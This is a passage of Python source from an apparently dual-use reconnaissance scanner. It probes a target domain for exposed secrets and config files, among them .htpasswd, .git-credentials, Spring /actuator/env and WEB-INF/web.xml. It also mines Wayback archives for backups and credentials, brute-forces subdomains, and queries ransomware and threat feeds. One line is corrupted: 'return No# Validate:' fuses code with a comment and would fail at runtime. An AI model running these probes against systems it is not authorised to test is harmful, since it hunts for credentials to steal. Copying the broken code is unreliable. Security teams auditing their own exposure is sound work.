        # ── Cloud / Infrastructure ──
        ("/actuator",                  "Spring Actuator",      "high"),
        ("/actuator/env",              "Spring Actuator /env", "critical"),
        ("/actuator/health",           "Spring Actuator Health","info"),
        ("/actuator/metrics",          "Spring Actuator Metrics","medium"),
        ("/actuator/beans",            "Spring Actuator Beans","medium"),
        ("/actuator/mappings",         "Spring Actuator Maps", "medium"),
        ("/health",                    "Health Check",         "info"),
        ("/metrics",                   "Metrics Endpoint",     "medium"),
        ("/status",                    "Status Page",          "info"),
        # ── Miscellaneous known paths ──
        ("/xmlrpc.php",                "XML-RPC (WP)",         "medium"),
        ("/crossdomain.xml",           "crossdomain.xml",      "low"),
        ("/clientaccesspolicy.xml",    "Client Access Policy", "low"),
        ("/.DS_Store",                 ".DS_Store (macOS)",    "medium"),
        ("/Thumbs.db",                 "Thumbs.db",            "low"),
        ("/web.config",                "IIS web.config",       "high"),
        ("/WEB-INF/web.xml",           "Java WEB-INF",         "critical"),
        ("/docker-compose.yml",        "Docker Compose",       "high"),
        ("/Dockerfile",                "Dockerfile",           "medium"),
        ("/.htpasswd",                 ".htpasswd",            "critical"),
        ("/.htaccess",                 ".htaccess",            "medium"),

        # ── Additional exposures mined from the nuclei-templates repo ──
        ("/.gem/credentials", "Ruby Gem::ConfigFile Credential - Exposure", "high"),
        ("/.msmtprc", "Msmtp - Config Exposure", "high"),
        ("/.remote-sync.json", "Atom Synchronization Exposure", "high"),
        ("/collibra.properties", "Collibra Properties Exposure", "high"),
        ("/config/databases.yml", "Symfony Database Configuration File - Detect", "high"),
        ("/configuration.yml", "Redmine Configuration File - Detect", "high"),
        ("/db/robomongo.json", "RoboMongo Credential - Exposure", "high"),
        ("/kcfinder/browse.php", "KCFinder - Exposure", "high"),
        ("/requestlogs", "ServiceStack Request Logs - Unauthenticated Access", "high"),
        ("/sftp.json", "VSCode SFTP File Exposure", "high"),
        ("/webapi/v1/system/accountmanage/account", "Lvmeng - UTS Disclosure", "high"),
        ("/.claude/settings.json", "Claude Code Project Settings Exposure", "medium"),
        ("/.coveralls.yml", "Coveralls Configuration File Exposure", "medium"),
        ("/.git-credentials", "Git Credentials - Detect", "medium"),
        ("/.git/", "Git Metadata Directory Exposure", "medium"),
        ("/.htdeployment", ".htdeployment - Files Tree Cache File", "medium"),
        ("/.php_cs.cache", "PHP-CS-Fixer Cache - File Disclosure", "medium"),
        ("/.vscode/", "Visual Studio Code Directories - Detect", "medium"),
        ("/Properties/launchSettings.json", "ASP.NET Launch Settings - Exposure", "medium"),
        ("/_ignition/logs", "Laravel Ignition - Log Viewer Information Disclosure", "medium"),
        ("/appconfigs", "Apache Pinot - Exposure", "medium"),
        ("/appspec.yml", "Appspec YML/YAML - Detect", "medium"),
        ("/artifactory/api/build", "JFrog Artifactory Build - Exposure", "medium"),
        ("/azuredeploy.json", "Azure Resource Manager Template - File Exposure", "medium"),
        ("/filezilla.xml", "Filezilla", "medium"),
        ("/ioncube/loader-wizard.php", "ioncube Loader Wizard Disclosure", "medium"),
        ("/issues.json", "Redmine Issues - Exposure", "medium"),
        ("/lfm.php", "Lazy File Manager", "medium"),
        ("/prober.php", "PHP Prober - Exposure", "medium"),
        ("/static/shards.html", "NGINX Shards Disclosure", "medium"),
        ("/.apdisk", "Apdisk - File Disclosure", "low"),
        ("/.badarg.log", "Badarg Log File Exposure", "low"),
        ("/.composer-auth.json", "Composer-auth Json File Disclosure", "low"),
        ("/.editorconfig", "Editor Configuration File - Detect", "low"),
        ("/.gcloudignore", "Google Cloud Ignore File Exposure", "low"),
        ("/.mailmap", "Git Mailmap File Disclosure", "low"),
        ("/.phpunit.result.cache", "PHPUnit Result Cache File Exposure", "low"),
        ("/.viminfo", "Viminfo - File Disclosure", "low"),
        ("/.vscode/launch.json", "Visual Studio Code launch.json Exposure", "low"),
        ("/?view=log", "ZoneMinder System Log - Detect", "low"),
        ("/Trace.axd", "ASP.NET Trace.AXD - Exposure", "low"),
        ("/Vagrantfile", "Vagrantfile Exposure", "low"),
        ("/Wiki.jsp?page=SystemInfo", "Apache JSPWiki - User IP Enumeration", "low"),
        ("/access.log", "Publicly accessible access-log file", "low"),
        ("/admin/master/console/config", "Keycloak Admin Console Configuration Disclosure", "low"),
        ("/anonymous-cli-metrics.json", "NPM Anonymous CLI Metrics Json", "low"),
        ("/buildspec.yml", "AWS CodeBuild Build Spec - Exposure", "low"),
        ("/cfcache.map", "Discover Cold Fusion cfcache.map Files", "low"),
        ("/database_credentials.inc", "Database Credentials File Exposure", "low"),
        ("/go.mod", "Go.mod Disclosure", "low"),
        ("/google-services.json", "Google Service Json", "low"),
        ("/jsapi_ticket.json", "JsAPI Ticket Json", "low"),
        ("/log/system.log", "ICEFlow VPN Disclosure", "low"),
        ("/pantheon.upstream.yml", "Pantheon upstream.yml Disclosure", "low"),
        ("/php.ini", "Php.ini File Disclosure", "low"),
        ("/phpsysinfo/index.php?disp=bootstrap", "phpSysInfo Exposure", "low"),
        ("/stats?json", "OpenTSDB - Detect", "low"),
        ("/storage.yml", "Ruby on Rails storage.yml File Disclosure", "low"),
        ("/usage/", "Webalizer Xtended Statistics Exposed", "low"),
    ]

    sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}

    # Fingerprint catch-all / WAF behaviour first so we don't report the same
    # generic 403/404/homepage for every path.
    base_sigs = _catchall_baseline(domain)
    # The site's own brand, so a CMS search page answering /phpinfo.php with
    # "phpinfo php · BrandMart" is recognised as the target's own routing rather
    # than an exposed product.
    brand = None
    for _scheme in ("https", "http"):
        try:
            _home = requests.get(f"{_scheme}://{domain}/", timeout=6, verify=False,
                                 allow_redirects=True,
                                 headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            brand = _site_brand(domain, _home)
            break
        except Exception:
            continue

    def probe(item):
        path, name, severity = item
        for scheme in ["https", "http"]:
            try:
                r = requests.get(
                    f"{scheme}://{domain}{path}",
                    timeout=5, allow_redirects=False,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"},
                    verify=False,
                )
                # Suppress catch-all responses (same as a random non-existent path)
                if _is_catchall(r, base_sigs, path) or _looks_soft_404(r):
                    return None
                # The target's own templated page is not a third-party exposure.
                if _is_site_own_page(r, brand):
                    return None
                if r.status_code not in (404, 410, 400, 501):
                    content_len = len(r.content)
                    if r.status_code in (200, 403, 500) and content_len > 0:
                        # Raw sensitive files must actually contain the file — a
                        # 200/403 HTML error page is a false positive.
                        if not _rawfile_validated(path, r.content):
                            return None
                        sev = severity
                        if r.status_code == 403:
                            sev = {"critical":"high","high":"medium","medium":"low","low":"info","info":"info"}.get(severity, severity)
                        return {
                            "path":         path,
                            "name":         name + (" [403 Forbidden]" if r.status_code == 403 else ""),
                            "severity":     sev,
                            "status":       r.status_code,
                            "size":         content_len,
                            "body_fp":      _body_fp(r, path),
                            "url":          f"{scheme}://{domain}{path}",
                            "content_type": r.headers.get("Content-Type", "")[:40],
                        }
                break
            except Exception:
                # HTTPS may simply not be served here — fall through to HTTP
                # instead of abandoning the probe entirely.
                continue
        return None

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
        raw = list(ex.map(probe, ENDPOINTS))

    found = sorted(
        [r for r in raw if r is not None],
        key=lambda x: (sev_order.get(x["severity"], 99), x["path"])
    )
    # Catch-all safety net: many rows sharing one status AND the same response
    # size are the host's single generic page, not distinct discoveries.
    _before = len(found)
    found = _drop_uniform_findings(found)
    _suppressed = _before - len(found)

    counts = {}
    for f in found:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1

    return {
        "total_probed":    len(ENDPOINTS),
        "total_found":     len(found),
        "suppressed_generic": _suppressed,
        "severity_counts": counts,
        "findings":        found,
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: SCREENSHOT (playwright → requests fallback)
# ═══════════════════════════════════════════════════════════════

def scan_screenshot(domain):
    """
    Site overview card:
    - thum.io screenshot (browser-rendered)
    - Page title + meta description
    - Favicon URL
    - Ransomware feed check (ransomware.live v2 API — no key needed, set RANSOMWARE_LIVE_API_KEY for pro)
    - Threat feed mentions (URLhaus, VirusTotal public)
    """
    import shutil

    result = {
        "method":        "thumio",
        "url":           f"https://{domain}",
        "public_url":    f"https://image.thum.io/get/width/1280/crop/800/noanimate/https://{domain}",
        "title":         None,
        "description":   None,
        "favicon_url":   f"https://www.google.com/s2/favicons?domain={domain}&sz=64",
        "logo_url":      f"https://logo.clearbit.com/{domain}",
        "ransomware":    [],
        "threat_feeds":  {},
        "cms":           None,
    }

    # ── Playwright local capture (best quality, optional) ──
    if shutil.which("playwright") or _has_playwright():
        try:
            pw = _screenshot_playwright(domain)
            if pw:
                result["method"] = "playwright"
                result["data"]   = pw.get("data")
                result["format"] = "base64_png"
        except Exception:
            pass

    # ── Fetch page title + meta description ──
    try:
        r = req(f"https://{domain}", timeout=10)
        if r and r.text:
            import re as _re
            t = _re.search(r"<title[^>]*>([^<]+)</title>", r.text, _re.I)
            if t:
                result["title"] = t.group(1).strip()[:120]
            d = _re.search(r'<meta[^>]+name=.description.[^>]+content=.([^"\'>]+).', r.text, _re.I)
            if not d:
                d = _re.search(r'<meta[^>]+content=.([^"\'>]+).[^>]+name=.description.', r.text, _re.I)
            if d:
                result["description"] = d.group(1).strip()[:250]
            # Detect CMS
            body = r.text.lower()
            if "wp-content" in body or "wp-includes" in body:
                result["cms"] = "WordPress"
            elif "joomla" in body:
                result["cms"] = "Joomla"
            elif "drupal" in body:
                result["cms"] = "Drupal"
            elif "shopify" in body:
                result["cms"] = "Shopify"
            elif "wix.com" in body:
                result["cms"] = "Wix"
    except Exception:
        pass

    # ── Ransomware.live v2 API — no auth, no key needed ──
    # Base URL: https://api.ransomware.live/v2
    # Correct endpoint: /searchvictims/<keyword>
    import os
    rw_api_key = os.environ.get("RANSOMWARE_LIVE_API_KEY", "").strip()
    rw_headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36", "Accept": "application/json"}
    if rw_api_key:
        rw_headers["X-API-Key"] = rw_api_key

    def rw_get(url):
        try:
            r = requests.get(url, headers=rw_headers, timeout=12, verify=False, allow_redirects=True)
            if r.status_code == 200:
                return r.json()
        except Exception:
            pass
        return No# Validate: only include victims that actually relate to our domain
    def _rw_match(v, dom):
        vn = (v.get("victim") or v.get("company") or "").lower()
        vw = (v.get("website") or v.get("url") or "").lower()
        dl = dom.lower()
        if dl in vw or dl in vn: return True
        base = dl.split(".")[0]
        if len(base) >= 5:
            import re as _re
            pat = r'(?<![a-z0-9])' + _re.escape(base) + r'(?![a-z0-9])'
            if _re.search(pat, vn) or _re.search(pat, vw): return True
        return False

    # Search full domain
    try:
        hits = rw_get(f"https://api.ransomware.live/v2/searchvictims/{domain}")
        if isinstance(hits, list):
            for v in hits[:10]:
                if _rw_match(v, domain):
                    result["ransomware"].append({
                        "group":       v.get("group", v.get("group_name", "")),
                        "date":        (v.get("attackdate") or v.get("discovered") or "")[:10],
                        "description": (v.get("description") or v.get("summary") or "")[:200],
                        "victim":      v.get("victim", ""),
                        "country":     v.get("country", ""),
                        "url":         v.get("website", v.get("url", "")),
                    })
    except Exception:
        pass

    # Search org name only if ≥5 chars (prevents short words from matching unrelated victims)
    try:
        base = domain.split(".")[0]
        if len(base) >= 5:
            hits2 = rw_get(f"https://api.ransomware.live/v2/searchvictims/{base}")
            if isinstance(hits2, list):
                existing = {r.get("victim","") for r in result["ransomware"]}
                for v in hits2[:10]:
                    if v.get("victim","") not in existing and _rw_match(v, domain):
                        result["ransomware"].append({
                            "group":       v.get("group", v.get("group_name", "")),
                            "date":        (v.get("attackdate") or v.get("discovered") or "")[:10],
                            "description": (v.get("description") or v.get("summary") or "")[:200],
                            "victim":      v.get("victim", ""),
                            "country":     v.get("country", ""),
                            "url":         v.get("website", v.get("url", "")),
                        })
    except Exception:
        pass

    if result["ransomware"]:
        result["ransomware_status"] = "found"
    else:
        result["ransomware_status"] = "clean"

    # ── URLhaus — malware URL database (no auth needed) ──
    try:
        r = requests.post(
            "https://urlhaus-api.abuse.ch/v1/host/",
            data={"host": domain},
            timeout=8,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"},
        )
        if r and r.status_code == 200:
            j = r.json()
            if j.get("query_status") != "no_results":
                result["threat_feeds"]["urlhaus"] = {
                    "status":     j.get("query_status", ""),
                    "urls_count": len(j.get("urls", [])),
                    "blacklists": j.get("blacklists", {}),
                }
    except Exception:
        pass

    return result


def _has_playwright():
    try:
        import playwright  # noqa
        return True
    except ImportError:
        return False


def _screenshot_playwright(domain):
    import base64
    from playwright.sync_api import sync_playwright
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-setuid-sandbox"])
        page_opts = {"viewport": {"width": 1280, "height": 800}}
        if http_profile(domain):
            page_opts["user_agent"] = profile_user_agent(domain)
            if profile_headers(domain):
                page_opts["extra_http_headers"] = profile_headers(domain)
        page = browser.new_page(**page_opts)
        page.goto(f"https://{domain}", wait_until="domcontentloaded", timeout=15000)
        page.wait_for_timeout(2000)
        png_bytes = page.screenshot(full_page=False)
        browser.close()
        b64 = base64.b64encode(png_bytes).decode()
        return {
            "method": "playwright",
            "format": "base64_png",
            "data": b64,
            "url": f"https://{domain}",
            "size": len(png_bytes),
        }


# ═══════════════════════════════════════════════════════════════
# MODULE: WAYBACK
# ═══════════════════════════════════════════════════════════════

_WAYBACK_CATS = [
    # (category, severity if still live, regex on the URL path+query)
    ("secrets & config", "critical", r'\.(env|ini|conf|config|cfg|ya?ml|properties|pem|key|p12|pfx|ovpn|kdbx)(\?|$)|/\.env|/\.git/|wp-config|credentials'),
    ("backups & dumps", "critical", r'\.(sql|sql\.gz|bak|backup|old|orig|save|swp|tar|tar\.gz|tgz|zip|rar|7z|gz|dump)(\?|$)'),
    ("logs & debug", "high", r'\.(log|trace)(\?|$)|/debug|phpinfo|/server-status|/_profiler|/actuator'),
    ("admin & internal", "medium", r'/(admin|administrator|wp-admin|phpmyadmin|cpanel|manager|console|dashboard|internal|private|staff)(/|$|\?)'),
    ("API & specs", "medium", r'/(api|graphql|v\d)(/|$)|swagger|openapi|\.wsdl|/rest/'),
    ("documents", "low", r'\.(pdf|docx?|xlsx?|csv|pptx?)(\?|$)'),
    ("with parameters", "info", r'\?[^#]*='),
]


def scan_wayback(domain):
    """
    Archived URLs, grouped by how interesting they are, and re-checked live.

    The old version took 150 archived URLs and listed 20 that contained a
    keyword. This pulls up to 5000 unique URLs, sorts them into risk groups,
    and asks whether the riskiest ones still answer today: an archived
    backup.zip that still returns 200 is a finding, not history.
    """
    results = {"snapshot": None, "urls": [], "interesting": [], "categories": {},
               "live": [], "findings": []}

    r = req(f"https://archive.org/wayback/available?url={domain}", timeout=15)
    if r:
        try:
            snap = r.json().get("archived_snapshots", {}).get("closest", {})
            if snap:
                results["snapshot"] = {"timestamp": snap.get("timestamp", "")[:8], "url": snap.get("url", "")}
        except Exception:
            pass

    limit = _env_int("KUMO_WAYBACK_LIMIT", 5000, 0)
    r = req(f"https://web.archive.org/cdx/search/cdx?url=*.{domain}&output=json"
            f"&fl=timestamp,original,statuscode,mimetype&collapse=urlkey&limit={limit}", timeout=45)
    rows = []
    if r:
        try:
            data = r.json()
            rows = data[1:] if len(data) > 1 else []
        except Exception:
            rows = []
    if rows:
        urls = sorted(set(row[1] for row in rows))
        timestamps = sorted(row[0] for row in rows)
        last_seen = {}
        for row in rows:
            last_seen[row[1]] = max(last_seen.get(row[1], ""), row[0])
        results["urls"] = urls[:300]
        results["range"] = f"{timestamps[0][:4]} - {timestamps[-1][:4]}" if timestamps else ""
        results["total"] = len(urls)

        cats = {name: [] for name, _s, _p in _WAYBACK_CATS}
        sev_of = {}
        for u in urls:
            low = u.lower()
            # static assets are never interesting on their own
            if re.search(r'\.(png|jpe?g|gif|svg|ico|css|woff2?|ttf|eot|webp|mp4)(\?|$)', low):
                continue
            for name, sev, pat in _WAYBACK_CATS:
                if re.search(pat, low):
                    cats[name].append(u)
                    sev_of[u] = sev
                    break
        results["categories"] = {k: v[:60] for k, v in cats.items() if v}
        results["category_counts"] = {k: len(v) for k, v in cats.items() if v}
        results["interesting"] = [u for name, _s, _p in _WAYBACK_CATS[:5] for u in cats[name]][:40]

        # re-check the riskiest archived URLs against the live site
        risky = [u for name, _s, _p in _WAYBACK_CATS[:3] for u in cats[name]]
        risky = risky[:_env_int("KUMO_WAYBACK_RECHECK", 40, 0)]
        base_cache = {}

        def live(u):
            try:
                host = (urlsplit(u).hostname or "").lower()
                dom = domain.split(":")[0].lower()
                if not (host == dom or host.endswith("." + dom)):
                    return None
                netloc = urlsplit(u).netloc
                if netloc not in base_cache:
                    base_cache[netloc] = _catchall_baseline(netloc)
                rr = requests.get(u, timeout=7, verify=False, allow_redirects=False,
                                  headers={"User-Agent": DEFAULT_UA})
            except Exception:
                return None
            if rr.status_code != 200 or not rr.content:
                return None
            path = urlsplit(u).path or "/"
            if _is_catchall(rr, base_cache.get(netloc), path) or _looks_soft_404(rr):
                return None
            if _looks_like_html(rr.content) and re.search(r'\.(sql|bak|zip|tar|gz|env|log|conf|ya?ml|ini|key|pem)(\?|$)', u.lower()):
                return None     # an HTML page where a file should be is the app's error page
            return {"url": u, "status": rr.status_code, "size": len(rr.content),
                    "archived": last_seen.get(u, "")[:8], "severity": sev_of.get(u, "medium")}
        if risky:
            with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
                results["live"] = [x for x in ex.map(live, risky) if x]
        for x in results["live"]:
            results["findings"].append({
                "name": f"Archived sensitive URL still live: {urlsplit(x['url']).path[:80]}",
                "severity": x["severity"], "url": x["url"], "status": x["status"], "size": x["size"],
                "detail": f"Seen in the Wayback Machine ({x['archived'] or 'date unknown'}) and still "
                          f"answers 200 with {x['size']} bytes today.",
                "confidence": "confirmed",
            })
    return results


# ═══════════════════════════════════════════════════════════════
# MODULE: SUBDOMAIN BRUTE FORCE
# ═══════════════════════════════════════════════════════════════

# ═══════════════════════════════════════════════════════════════
# SHARED: per-scan memo, DNS chains, wildcard profile, HTTP probe
# ═══════════════════════════════════════════════════════════════

_ONCE = {}
_ONCE_LOCK = threading.Lock()
_ONCE_TTL = 900


def _once(key, fn):
    """
    Run fn() once per key for _ONCE_TTL seconds; concurrent callers wait.

    Modules run in parallel, and several of them (subdomains, takeover, the
    surface sweep) need the same subdomain inventory. Without this each one
    re-queried every passive source; with it the second caller waits for the
    first and gets the same object.
    """
    import time as _t
    with _ONCE_LOCK:
        ent = _ONCE.get(key)
        fresh = bool(ent) and (not ent["ev"].is_set() or _t.time() - ent["t"] < _ONCE_TTL)
        owner = not fresh
        if owner:
            ent = {"ev": threading.Event(), "val": None, "t": _t.time()}
            _ONCE[key] = ent
    if owner:
        try:
            ent["val"] = fn()
        finally:
            ent["t"] = _t.time()
            ent["ev"].set()
        return ent["val"]
    ent["ev"].wait(timeout=600)
    return ent["val"]


def _registrable(host):
    """Organisational (registrable) domain of a hostname: a.b.example.co.uk -> example.co.uk."""
    host = (host or "").strip(".").lower()
    parents = _parent_domains(host)
    if parents:
        return parents[-1]
    return host


def _dns_chain(name):
    """
    Resolve a name, keeping the CNAME chain.

    Returns {"status": ok|nxdomain|error, "cnames": [...], "ips": [...]}.
    Uses DNS over HTTPS so the CNAME chain is visible; falls back to the system
    resolver for addresses when DoH fails.
    """
    out = {"status": "error", "cnames": [], "ips": []}
    ans, status = dns_query_ex(name, "A")
    out["status"] = status
    for a in ans or []:
        t, d = a.get("type"), (a.get("data") or "").rstrip(".").lower()
        if t == 5 and d:
            out["cnames"].append(d)
        elif t == 1 and d:
            out["ips"].append(d)
    if status == "error" and not out["ips"]:
        try:
            out["ips"] = sorted({ai[4][0] for ai in socket.getaddrinfo(name, None, socket.AF_INET)})
            out["status"] = "ok"
        except Exception:
            pass
    return out


def _host_ips(name):
    """All IPv4 addresses for a name via the system resolver (empty on failure)."""
    try:
        return sorted({ai[4][0] for ai in socket.getaddrinfo(name, None, socket.AF_INET, socket.SOCK_STREAM)})
    except Exception:
        return []


def _wildcard_profile(domain, probes=3):
    """
    What a random, non-existent subdomain resolves to.

    One random name and one IP is not enough: a wildcard behind a round-robin
    CDN answers each lookup with a different address, so comparing every hit to
    a single IP let 82 of 109 brute-force names through as real hosts. This
    keeps every address and /24 seen across several random names, so a hit
    landing anywhere in that pool is recognised as the wildcard.
    """
    import random as _rnd, string as _s
    prof = {"wildcard": False, "ips": set(), "nets": set()}
    for _ in range(probes):
        name = "".join(_rnd.choices(_s.ascii_lowercase + _s.digits, k=14)) + "." + domain
        ips = _host_ips(name)
        if ips:
            prof["wildcard"] = True
            for ip in ips:
                prof["ips"].add(ip)
                prof["nets"].add(".".join(ip.split(".")[:3]))
    return prof


def _wildcard_hit(ips, prof):
    """True if every address of a hit belongs to the wildcard pool."""
    if not prof or not prof.get("wildcard") or not ips:
        return False
    return all(ip in prof["ips"] or ".".join(ip.split(".")[:3]) in prof["nets"] for ip in ips)


def _http_probe(host, timeout=6):
    """
    One request to a host: status, title, server, final URL, platforms, CDN.

    The difference between "resolves" and "serves something": a subdomain list
    that only knows DNS answers cannot tell a live app from a parked record.
    """
    out = {"host": host, "status": None, "title": "", "server": "", "url": "",
           "scheme": None, "platforms": [], "size": 0}
    if not HAS_REQUESTS:
        return out
    for scheme in ("https", "http"):
        try:
            r = requests.get(f"{scheme}://{host}/", timeout=timeout, verify=False,
                             allow_redirects=True,
                             headers={"User-Agent": DEFAULT_UA, "Accept": "*/*"})
        except Exception:
            continue
        out.update({"status": r.status_code, "scheme": scheme, "url": r.url,
                    "server": r.headers.get("Server", "")[:60], "size": len(r.content or b"")})
        out["title"] = _page_title(r)[:120]
        try:
            out["platforms"] = _platform_fingerprint((r.text or "")[:100000], dict(r.headers),
                                                     {c.name: c.value for c in r.cookies})
        except Exception:
            pass
        break
    return out


def _once_reset(domain):
    """Forget cached per-domain results, so a new scan starts fresh.
    Skipped while another scan of the same domain is running: wiping its
    results would make it fetch everything twice."""
    d = (domain or "").lower()
    with _HCACHE_LOCK:
        live = (_HCACHE.get(d) or {}).get("refs", 0) > 0
    if live:
        return
    with _ONCE_LOCK:
        for k in [k for k in _ONCE if isinstance(k, tuple) and len(k) > 1
                  and (k[1] == d or str(k[1]).endswith("." + d))]:
            _ONCE.pop(k, None)


def scan_bruteforce(domain):
    wordlist = [
        "www", "mail", "ftp", "webmail", "smtp", "pop", "ns1", "ns2", "ns3",
        "dns", "mx", "cloud", "git", "gitlab", "jenkins", "api", "dev", "staging",
        "stg", "test", "beta", "alpha", "demo", "app", "apps", "admin", "panel",
        "portal", "dashboard", "monitor", "grafana", "kibana", "vpn", "remote",
        "rdp", "ssh", "proxy", "cdn", "static", "assets", "img", "images", "media",
        "files", "docs", "wiki", "blog", "forum", "shop", "store", "pay", "billing",
        "support", "help", "status", "db", "database", "mysql", "postgres", "redis",
        "elastic", "mongo", "backup", "bk", "old", "legacy", "new", "v2", "m", "mobile",
        "sso", "auth", "login", "oauth", "id", "accounts", "ci", "cd", "deploy",
        "build", "registry", "docker", "k8s", "sentry", "jira", "confluence",
        "s3", "storage", "archive", "logs", "metrics", "api2", "gateway", "gw",
        "sandbox", "qa", "uat", "preprod", "crm", "erp", "upload", "download",
        "autodiscover", "exchange", "owa", "cpanel", "whm", "plesk", "webmin",
    ]

    # ── Wildcard DNS detection ──
    # Several random names, every address they return, and their /24s: a
    # round-robin wildcard answers each lookup with a different address.
    wprof = _wildcard_profile(domain)
    wildcard_ip = sorted(wprof["ips"])[0] if wprof["ips"] else None

    def check(prefix):
        fqdn = f"{prefix}.{domain}"
        try:
            ips = _host_ips(fqdn)
            if not ips:
                raise LookupError(fqdn)
            ip = ips[0]
            if _wildcard_hit(ips, wprof):
                return {"subdomain": fqdn, "ip": ip, "alive": False, "wildcard": True}
            # Verify it's a real host — do an HTTP probe, skip pure redirects
            try:
                probe = requests.get(
                    f"https://{fqdn}", timeout=4, allow_redirects=False,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}, verify=False
                )
                # Accept 200, 401, 403, 404, 500 — these are real responses
                # Reject 301/302 that redirect OUT of the domain (catches wildcard CDN redirects)
                if probe.status_code in (301, 302, 307, 308):
                    location = probe.headers.get("location", "")
                    _lh = (urlsplit(location).hostname or "").lower() if "://" in location else domain
                    if not (_lh == domain or _lh.endswith("." + domain)):
                        return {"subdomain": fqdn, "ip": ip, "alive": False, "redirect": location}
            except Exception:
                pass  # Can't HTTP probe — DNS hit is enough evidence
            return {"subdomain": fqdn, "ip": ip, "alive": True}
        except Exception:
            return {"subdomain": fqdn, "ip": None, "alive": False}

    with concurrent.futures.ThreadPoolExecutor(max_workers=40) as ex:
        results = list(ex.map(check, wordlist))

    found = [r for r in results if r["alive"]]
    return {
        "found": found,
        "total_checked": len(wordlist),
        "wildcard_detected": wprof["wildcard"],
        "wildcard_ip": wildcard_ip,
        "wildcard_ips": sorted(wprof["ips"]),
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: SUBDOMAIN SCANNER (multi-source)
# ═══════════════════════════════════════════════════════════════

def _shodan_internetdb_hostnames(domain, max_ips=5, timeout=10):
    """
    Subdomains from Shodan's InternetDB, free and keyless.

    InternetDB answers per IP and returns a `hostnames` list for it. Kumo
    already fetched that in scan_shodan and then dropped it on the floor; this
    reads the same endpoint for subdomain discovery.

    The catch, and the reason for the filter below: those hostnames belong to
    the IP, not to the target. On shared hosting, or behind a CDN, the same
    address serves many customers, so the list routinely contains other
    people's domains. Feeding it in unfiltered would put strangers' hostnames
    in the operator's subdomain list and call them findings. Only names that
    are genuinely under the target domain are kept.
    """
    out = set()
    try:
        ips = resolve(domain) or {}
    except Exception:
        return out, "error"
    v4 = (ips.get("v4") or [])[:max_ips]
    if not v4:
        return out, "no_ips"

    suffix = "." + domain.lower().strip(".")
    status = {"ok": False, "err": False}

    def one(ip):
        try:
            r = req(f"https://internetdb.shodan.io/{ip}", timeout=timeout)
            if not r:
                status["err"] = True
                return set()
            status["ok"] = True
            found = set()
            for h in (r.json().get("hostnames") or []):
                h = str(h).strip().lower().rstrip(".").lstrip("*.")
                # strictly under the target domain, and not the apex itself
                if h.endswith(suffix) and h != domain.lower():
                    found.add(h)
            return found
        except Exception:
            status["err"] = True
            return set()

    with concurrent.futures.ThreadPoolExecutor(max_workers=min(5, len(v4))) as ex:
        for s in ex.map(one, v4):
            out |= s
    if status["ok"]:
        return out, "ok"
    return out, "error" if status["err"] else "no_data"


def scan_subdomains(domain):
    """
    Passive subdomain inventory, computed once per scan and shared with the
    takeover module and the live-surface sweep.
    """
    return _once(("subdomains", domain.lower()), lambda: _scan_subdomains_raw(domain))


# ── Subdomains of subdomains ─────────────────────────────────────────
# Passive sources list deep names (api.dev.example.com) only when a certificate
# or a DNS log happened to see them. Teams that run a whole environment under
# one label (dev., staging., eu., corp.) usually have many more. Kumo picks the
# busiest of those "zones" and looks inside each one:
#   - certificate logs for that zone alone (%.dev.example.com): crt.sh often
#     times out on a large apex, but answers for one zone
#   - a short wordlist under the zone, with the zone's own wildcard check
#   - zones found this way can be opened in turn (KUMO_DEEP_LEVELS, default 2)
# A wildcard certificate (*.dev.example.com) is the strongest hint: someone
# bought a certificate because names live there.
_DEEP_WORDS = (
    "www", "api", "app", "apps", "admin", "portal", "dev", "test", "qa", "uat", "stage", "staging",
    "prod", "preprod", "beta", "demo", "sandbox", "internal", "intranet", "vpn", "mail", "smtp",
    "webmail", "auth", "sso", "login", "id", "git", "gitlab", "jenkins", "ci", "build", "grafana",
    "kibana", "monitor", "status", "metrics", "db", "mysql", "postgres", "redis", "backup", "old",
    "new", "cdn", "static", "assets", "img", "media", "files", "docs", "wiki", "jira", "confluence",
    "k8s", "kube", "registry", "docker", "proxy", "gw", "gateway", "m", "web", "secure", "v1", "v2",
)
_ZONE_HINTS = {"dev", "development", "staging", "stage", "stg", "test", "qa", "uat", "int", "internal",
               "corp", "prod", "preprod", "eu", "us", "asia", "api", "cloud", "k8s", "aws", "azure", "gcp",
               "lab", "labs", "infra", "ops", "admin", "sandbox"}


def _crtsh_entries(domain):
    """crt.sh entries for %.domain, fetched once per scan (None when crt.sh failed)."""
    def _get():
        try:
            r = req(f"https://crt.sh/?q=%.{domain}&output=json", timeout=25)
            return r.json() if r else None
        except Exception:
            return None
    return _once(("crtsh", domain), _get)


def _crtsh_names(entries, suffix):
    """(names, wildcard zones) under suffix from crt.sh entries."""
    names, zones = set(), set()
    for entry in entries or []:
        for raw in str(entry.get("name_value", "")).split("\n"):
            n = raw.strip().lower().rstrip(".")
            if not n:
                continue
            if n.startswith("*."):
                z = n[2:]
                if z.endswith("." + suffix):
                    zones.add(z)
                n = z
            if n.endswith("." + suffix) and n != suffix:
                names.add(n)
    return names, zones


# ── More certificate logs than crt.sh ────────────────────────────────
# crt.sh is the richest index but it is often slow or down on big domains.
# Three other free CT indexes see the same logs from another angle:
#   certspotter  SSLMate Cert Spotter API (free without a key for a small
#                hourly budget; CERTSPOTTER_API_KEY lifts it)
#   shodan-ctl   Shodan's own CT log mirror (ctl.shodan.io), hostnames list
